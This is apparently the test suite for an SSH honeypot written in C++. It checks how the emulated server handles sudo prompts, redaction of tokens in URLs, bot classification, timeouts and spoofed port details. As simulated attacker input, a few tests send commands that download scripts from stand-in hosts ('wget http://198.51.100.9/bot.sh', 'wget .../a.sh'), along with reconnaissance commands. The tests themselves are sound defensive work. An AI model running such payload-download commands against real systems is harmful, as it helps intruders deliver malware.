    EXPECT_EQ("exec_complete", ends.front().detail.at("session_end_reason").get<std::string>());
    EXPECT_FALSE(ends.front().detail.at("pty_requested").get<bool>());
    EXPECT_TRUE(ends.front().detail.contains("agent_compatible"));
    EXPECT_TRUE(ends.front().detail.contains("agent_reason"));
}

// The script an exec request carries on stdin is recorded, and a token
// in a URL inside it is redacted exactly as in the command itself.
TEST(SshServer, ExecStdinIsRecordedWithUrlsRedacted) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_exec("sh"));
        client.write("wget http://198.51.100.9/bot.sh?token=SECRETTOKEN123\n");
        (void)client.read_for(1000ms);
    }

    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    ASSERT_FALSE(commands.empty());
    const std::string recorded = commands.front().detail.at("stdin").get<std::string>();
    EXPECT_EQ(std::string::npos, recorded.find("SECRETTOKEN123")) << recorded;
    EXPECT_NE(std::string::npos, recorded.find("[redacted]")) << recorded;
}

TEST(SshServer, SessionEndCarriesAClassification) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_for(200ms);

        // Pasted at machine speed, which is what a script looks like.
        client.write("whoami\rid\runame -a\rpwd\r");
        (void)client.read_for(500ms);
        client.write("exit\r");
        (void)client.read_for(200ms);
    }

    const auto ends = Honeypot::of_type(honeypot.events(), EventType::SshSessionEnd);
    ASSERT_FALSE(ends.empty());
    const auto& end = ends.front();
    EXPECT_GE(end.detail.at("command_count").get<int>(), 4);
    EXPECT_EQ("bot", end.detail.at("classification").get<std::string>());
    EXPECT_LT(end.detail.at("classification_score").get<double>(), 0.0);
    EXPECT_EQ("shell", end.detail.at("channel_mode").get<std::string>());
    EXPECT_EQ("shell_exit", end.detail.at("session_end_reason").get<std::string>());
    EXPECT_FALSE(end.detail.at("agent_compatible").get<bool>());
}

// Sudo on the wire, in an interactive channel: the prompt, the
// password with echo off, the rest of the line after it, and a held
// pipeline sudo whose prefix output arrives before the prompt and
// whose effects happen once.
TEST(SshServer, SudoPromptPasswordAndPipeOnTheWire) {
    Honeypot honeypot("", R"(
credentials:
  - { username: "deploy", password: "deploy" }
)");
    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("deploy", "deploy"));
    ASSERT_TRUE(client.open_session_channel());
    ASSERT_TRUE(client.request_shell());
    (void)client.read_until("$ ");

    client.write("echo A >> /tmp/x; echo before; sudo id | cat; echo after\r");
    const std::string prompted = client.read_until("[sudo] password for deploy: ");
    EXPECT_NE(std::string::npos, prompted.find("before")) << prompted;
    EXPECT_LT(prompted.find("before"), prompted.find("[sudo]")) << prompted;
    EXPECT_EQ(std::string::npos, prompted.find("uid=0")) << prompted;

    client.write("s3cretpw\r");
    const std::string answered = client.read_until("$ ");
    EXPECT_NE(std::string::npos, answered.find("uid=0(root)")) << answered;
    EXPECT_NE(std::string::npos, answered.find("after")) << answered;
    EXPECT_EQ(std::string::npos, answered.find("before")) << answered;
    // The password itself was not echoed back.
    EXPECT_EQ(std::string::npos, answered.find("deploy\r\ndeploy")) << answered;

    client.write("cat /tmp/x\r");
    const std::string shown = client.read_until("$ ");
    EXPECT_NE(std::string::npos, shown.find("\r\nA\r\n")) << shown;
    EXPECT_EQ(std::string::npos, shown.find("A\r\nA")) << shown;

    // Ctrl-C at a prompt drops the rest and keeps the prefix.
    client.write("sudo -k; sudo whoami | cat; echo never\r");
    (void)client.read_until("[sudo] password for deploy: ");
    client.write("\x03");
    const std::string interrupted = client.read_until("$ ");
    EXPECT_EQ(std::string::npos, interrupted.find("never")) << interrupted;
    // Echo was off at the prompt, so nothing ended the prompt line:
    // the shell prompt starts on a fresh line, not glued to it.
    EXPECT_TRUE(interrupted.starts_with("\r\n")) << interrupted;
    client.write("whoami\r");
    const std::string who = client.read_until("$ ");
    EXPECT_NE(std::string::npos, who.find("deploy")) << who;
    client.write("exit\r");
    (void)client.read_for(300ms);
    // The password line is a placeholder event, never a command.
    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    bool placeholder = false;
    for (const auto& command : commands) {
        const std::string recorded = command.detail.at("command").get<std::string>();
        EXPECT_EQ(std::string::npos, recorded.find("s3cretpw")) << recorded;
        placeholder = placeholder || recorded == "[sudo password]";
    }
    EXPECT_TRUE(placeholder);
}

// Echoes and prompts are a few bytes each; with Nagle on, each one waits
// for the peer's delayed ACK, a constant ~40 ms no real sshd shows. The
// socket the service accepted carries TCP_NODELAY.
TEST(SshServer, AcceptedSocketHasTcpNodelay) {
    const Honeypot honeypot;
    EXPECT_EQ(std::optional<int>(1), arapuca::testing::accepted_tcp_nodelay(honeypot.port()));
}

// sudo in an EXIT trap runs after the session has said goodbye, when no
// terminal is left to ask for a password. On the wire the trap is refused,
// the session ends, and the daemon goes on serving: a second connection
// logs in and runs a command.
TEST(SshServer, SudoInExitTrapLeavesTheDaemonServing) {
    const Honeypot honeypot("", R"(
credentials:
  - { username: "deploy", password: "deploy" }
)");
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("deploy", "deploy"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_until("$ ");
        client.write("trap 'sudo id' EXIT\r");
        (void)client.read_until("$ ");
        client.write("exit\r");
        const std::string goodbye = client.read_for(1000ms);
        EXPECT_NE(std::string::npos, goodbye.find("logout")) << goodbye;
        EXPECT_NE(std::string::npos, goodbye.find("a terminal is required")) << goodbye;
        EXPECT_EQ(std::string::npos, goodbye.find("uid=0")) << goodbye;
    }
    std::this_thread::sleep_for(500ms);

    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("deploy", "deploy"));
    ASSERT_TRUE(client.open_session_channel());
    ASSERT_TRUE(client.request_shell());
    (void)client.read_until("$ ");
    client.write("whoami\r");
    const std::string who = client.read_until("$ ");
    EXPECT_NE(std::string::npos, who.find("deploy")) << who;
    client.write("exit\r");
    (void)client.read_for(300ms);
}

// Disconnecting at a sudo prompt keeps what ran before it: the
// prefix's /tmp file is harvested into the persona memory, so the
// next session sees it, instead of vanishing with the held line.
TEST(SshServer, DisconnectAtSudoPromptKeepsPrefixTmpFile) {
    Honeypot honeypot("", R"(
credentials:
  - { username: "deploy", password: "deploy" }
)");
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("deploy", "deploy"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_until("$ ");
        client.write(
            "echo heldmark >> /tmp/heldmark; wget http://198.51.100.7/a.sh; "
            "sudo id | cat\r");
        (void)client.read_until("[sudo] password for deploy: ");
        // The prefix URL was captured at the prompt, before any
        // password or disconnect could lose it.
        EXPECT_EQ(1U, honeypot.captured().size());
    }
    // Let the session thread notice the disconnect and finish.
    std::this_thread::sleep_for(500ms);

    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("deploy", "deploy"));
    ASSERT_TRUE(client.open_session_channel());
    ASSERT_TRUE(client.request_shell());
    (void)client.read_until("$ ");
    client.write("cat /tmp/heldmark\r");
    const std::string shown = client.read_until("$ ");
    EXPECT_NE(std::string::npos, shown.find("heldmark")) << shown;
    client.write("exit\r");
    (void)client.read_for(300ms);
}

TEST(SshServer, SeveralSessionsAtOnce) {
    Honeypot honeypot;
    std::vector<std::thread> clients;
    std::atomic<int> succeeded{0};

    clients.reserve(4);
    for (int i = 0; i < 4; ++i) {
        clients.emplace_back([&honeypot, &succeeded] {
            Client client(honeypot.port());
            if (!client.connect()) {
                return;
            }
            if (client.authenticate("root", "123456") != SSH_AUTH_SUCCESS) {
                return;
            }
            if (!client.open_session_channel() || !client.request_shell()) {
                return;
            }
            (void)client.read_for(200ms);
            client.write("whoami\r");
            if (client.read_for(300ms).find("root") != std::string::npos) {
                ++succeeded;
            }
        });
    }
    for (auto& thread : clients) {
        thread.join();
    }
    EXPECT_EQ(4, succeeded.load());
}

// A client that connects and says nothing must not hold a session slot for as
// long as it likes. The server sends its banner, then waits for the client's
// key exchange; with no bytes arriving, it has to hang up within the
// pre-auth bound: 30 seconds, or the configured session timeout when that
// is shorter. The fixture configures five seconds, which the bound used to
// ignore.
TEST(SshServer, SilentClientIsDisconnectedBeforeLogin) {
    const Honeypot pot;

    const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
    ASSERT_GE(fd, 0);
    sockaddr_in address{};
    address.sin_family = AF_INET;
    address.sin_port = htons(pot.port());
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    // The socket API takes a generic sockaddr for protocol-specific addresses.
    // NOLINTNEXTLINE(cppcoreguidelines-pro-type-reinterpret-cast)
    const auto* socket_address = reinterpret_cast<const sockaddr*>(&address);
    ASSERT_EQ(0, ::connect(fd, socket_address, sizeof(address)));

    // Longer than the server's bound, so a hang shows up as -1, not as EOF.
    timeval receive_timeout{};
    receive_timeout.tv_sec = 60;
    ASSERT_EQ(0,
              ::setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &receive_timeout, sizeof(receive_timeout)));

    const auto start = std::chrono::steady_clock::now();
    std::array<char, 512> buffer{};
    ssize_t received = ::recv(fd, buffer.data(), buffer.size(), 0);
    while (received > 0) {
        received = ::recv(fd, buffer.data(), buffer.size(), 0);
    }
    const auto waited = std::chrono::steady_clock::now() - start;
    ::close(fd);

    EXPECT_EQ(0, received) << "the server kept a silent client open";
    EXPECT_GE(waited, 4s);
    EXPECT_LT(waited, 20s);
}

TEST(SshServer, StopDisconnectsAnOpenSession) {
    auto honeypot = std::make_unique<Honeypot>();
    Client client(honeypot->port());
    ASSERT_TRUE(client.connect());

    const auto start = std::chrono::steady_clock::now();
    honeypot.reset();
    EXPECT_LT(std::chrono::steady_clock::now() - start, 2s);
}

}  // namespace

// The shell announces port 22, the port the attacker dialled, never
// the container's bound port behind the host mapping.
TEST(SshServer, TheShellAnnouncesPort22NotTheBoundPort) {
    const Honeypot honeypot;
    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
    ASSERT_TRUE(client.open_session_channel());
    ASSERT_TRUE(client.request_exec("echo $SSH_CONNECTION; netstat; cat /proc/net/tcp"));
    const std::string out = client.read_for(std::chrono::milliseconds(1000));
    EXPECT_NE(std::string::npos, out.find("10.0.3.14 22")) << out;
    EXPECT_EQ(std::string::npos, out.find(std::to_string(honeypot.port()))) << out;
    EXPECT_NE(std::string::npos, out.find("srv-web-03:ssh")) << out;  // bare netstat names hosts
    EXPECT_NE(std::string::npos, out.find("0E03000A:0016")) << out;
}

// A publickey query for a key the server does not know is refused,
// never PK_OK, and one connection cannot mint unbounded query events.
TEST(SshServer, PublickeyQueriesAreRefusedAndCapped) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        EXPECT_EQ(SSH_AUTH_DENIED, client.query_key("root"));
        for (std::size_t i = 0; i < arapuca::limits::kMaxPublickeyQueriesPerConnection + 8; ++i) {
            if (client.query_key("root") == SSH_AUTH_ERROR) {
                break;
            }
        }
    }
    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::SshAuthAttempt);
    EXPECT_LE(attempts.size(), arapuca::limits::kMaxPublickeyQueriesPerConnection);
    EXPECT_FALSE(attempts.empty());
}
